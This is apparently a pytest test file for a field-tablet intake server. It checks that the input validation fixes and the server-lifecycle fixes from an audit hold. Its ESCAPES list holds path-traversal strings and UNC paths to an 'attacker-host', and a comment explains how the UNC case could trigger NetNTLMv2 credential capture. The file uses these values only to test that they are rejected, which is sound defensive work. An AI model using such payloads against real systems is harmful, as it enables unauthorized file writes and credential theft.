from __future__ import annotations

"""The field-tablet server validates its input and tells the truth about serving.

Four defects from the 2026-08-07 GUI audit, all in one component, all compounding into
the same outcome: **a pilot spends a flight entering measurements into a tablet talking
to a server that never bound, while the office laptop shows a healthy QR code.**

  1. `short_id` went straight into `repo_root / "sites" / short_id` with only
     `min_length=1`, from an HTTP POST on the office LAN.
  2. `started_listening` was emitted BEFORE the bind.
  3. uvicorn exits a failed bind via `SystemExit` (BaseException), so the
     `except Exception` handler never ran and `failed` was never emitted.
  4. On failure the panel re-enabled Start but never cleared `_server`, and
     `_on_start_clicked` early-returns when `_server` is set — a live-looking button
     that did nothing, with no exit but restarting the app.

And nothing called `shutdown()`, so the port stayed held and caused (2)/(3) next launch.
"""

from pathlib import Path

import pytest

pytest.importorskip("PySide6")
pytest.importorskip("pytestqt")
pytest.importorskip("fastapi")

from fastapi.testclient import TestClient

from terranova_operator.field_tablet.server import build_app
from terranova_operator.services.intake_draft import (
    UnsafeShortId,
    draft_path,
    validate_short_id,
)

# --------------------------------------------------------------------------- #
# 1. short_id is a directory NAME, and it arrives over the network             #
# --------------------------------------------------------------------------- #

#: Each of these previously produced a real filesystem path outside sites/.
#: The UNC case is the escalation: `save_draft` calls `mkdir(parents=True)`, so it
#: makes the operator's Windows box authenticate outbound to an attacker-controlled
#: SMB server — NetNTLMv2 capture from one unauthenticated-adjacent POST.
ESCAPES = [
    "../../../../Users/badwo/x",     # traversal
    "..",                            # bare parent
    "C:/Windows/Temp/x",             # drive-absolute REPLACES the join
    "//attacker-host/share/x",       # UNC — outbound SMB auth
    "\\\\attacker-host\\share\\x",   # UNC, Windows separators
    "a/b",                           # nested, escapes the single-name contract
    "",                              # empty
]


@pytest.mark.parametrize("bad", ESCAPES)
def test_draft_path_refuses_a_short_id_that_is_not_a_plain_name(bad):
    """🔴 THE SECURITY BOUNDARY, enforced at the join so every caller inherits it —
    `load_draft`, `save_draft`, `delete_draft`, `preview_site_toml`,
    `promote_to_site_toml` all route through here."""
    with pytest.raises(UnsafeShortId):
        draft_path(Path("C:/repo"), bad)


def test_a_normal_site_id_is_still_accepted():
    """Guards the guard: real site ids must keep working, or intake breaks."""
    assert validate_short_id("permian-block072-2026-07-31")
    assert draft_path(Path("C:/repo"), "permian-block072-2026-07-31").name


@pytest.mark.parametrize("bad", ESCAPES)
def test_the_endpoint_rejects_it_with_a_400(tmp_path, bad):
    """The boundary is `draft_path`, but the endpoint should answer truthfully rather
    than 500 — and never let the write be attempted."""
    client = TestClient(build_app(tmp_path, on_submission=lambda _s: None,
                                  auth_code="123456"))

    resp = client.post("/api/intake-submit",
                       json={"short_id": bad, "auth_code": "123456"})

    assert resp.status_code in (400, 422), (
        f"{bad!r} was not rejected — status {resp.status_code}")


def test_a_valid_submission_still_writes(tmp_path):
    """The whole point of the server. If this breaks, the pilot's readings are lost
    just as surely as by the bug above."""
    seen: list[str] = []
    client = TestClient(build_app(tmp_path, on_submission=seen.append,
                                  auth_code="123456"))

    resp = client.post("/api/intake-submit", json={
        "short_id": "blk-2026-08-08", "auth_code": "123456", "pilot": "O. Operator",
    })

    assert resp.status_code == 200, resp.text
    assert seen == ["blk-2026-08-08"]
    assert (tmp_path / "sites" / "blk-2026-08-08" / ".intake-draft.toml").is_file()


def test_a_wrong_auth_code_is_still_refused(tmp_path):
    """The auth check moved to a constant-time compare; it must still refuse."""
    client = TestClient(build_app(tmp_path, on_submission=lambda _s: None,
                                  auth_code="123456"))

    assert client.post("/api/intake-submit",
                       json={"short_id": "blk", "auth_code": "000000"}
                       ).status_code == 401
    assert client.post("/api/intake-submit",
                       json={"short_id": "blk"}).status_code == 401


# --------------------------------------------------------------------------- #
# 2. The panel must recover from the most common failure there is              #
# --------------------------------------------------------------------------- #


def test_a_failed_start_leaves_the_panel_usable(qtbot, tmp_path):
    """🔴 THE STRANDING. `_on_server_failed` re-enabled Start but never cleared
    `_server`, and `_on_start_clicked` begins `if self._server is not None: return`.
    So after a port conflict the button looked live and did nothing — forever. The
    only exit was restarting the app, on the single most likely failure (the port held
    by this app's own previous run, because shutdown was never wired)."""
    from terranova_operator.screens.intake_panels.field_tablet import FieldTabletPanel

    class _DeadServer:
        """Stands in for a server thread that failed to bind. Needs `deleteLater`
        because the panel now disposes of it — which is the fix."""

        def deleteLater(self) -> None:  # noqa: N802 - Qt naming
            pass

    panel = FieldTabletPanel(tmp_path)
    qtbot.addWidget(panel)
    panel._server = _DeadServer()

    panel._on_server_failed("Could not start: port 8765 is already in use.")

    assert panel._server is None, (
        "the panel kept a dead server, so Start is now a silent no-op")
    assert "8765" in panel._url_label.text(), (
        "the operator is not told which port, or why")


def test_the_intake_screen_shuts_its_panels_down(qtbot, monkeypatch):
    """🔴 `shutdown()` claimed a MainWindow caller from the day it was written, and
    there was none — no `closeEvent` existed. The uvicorn QThread outlived the window
    and kept TCP 8765 bound, which is what made the next launch fail."""
    from terranova_operator.screens.inspection_intake import InspectionIntakeScreen

    screen = InspectionIntakeScreen()
    qtbot.addWidget(screen)
    called: list[str] = []
    monkeypatch.setattr(screen._field_tablet_panel, "shutdown",
                        lambda: called.append("shutdown"))

    screen.shutdown_panels()

    assert called == ["shutdown"]


def test_one_failing_panel_does_not_block_the_others(qtbot, monkeypatch):
    """Teardown is best-effort: a panel that raises must not stop the app closing, or
    the operator cannot quit."""
    from terranova_operator.screens.inspection_intake import InspectionIntakeScreen

    screen = InspectionIntakeScreen()
    qtbot.addWidget(screen)
    monkeypatch.setattr(
        screen._field_tablet_panel, "shutdown",
        lambda: (_ for _ in ()).throw(RuntimeError("synthetic")))

    screen.shutdown_panels()          # must not raise
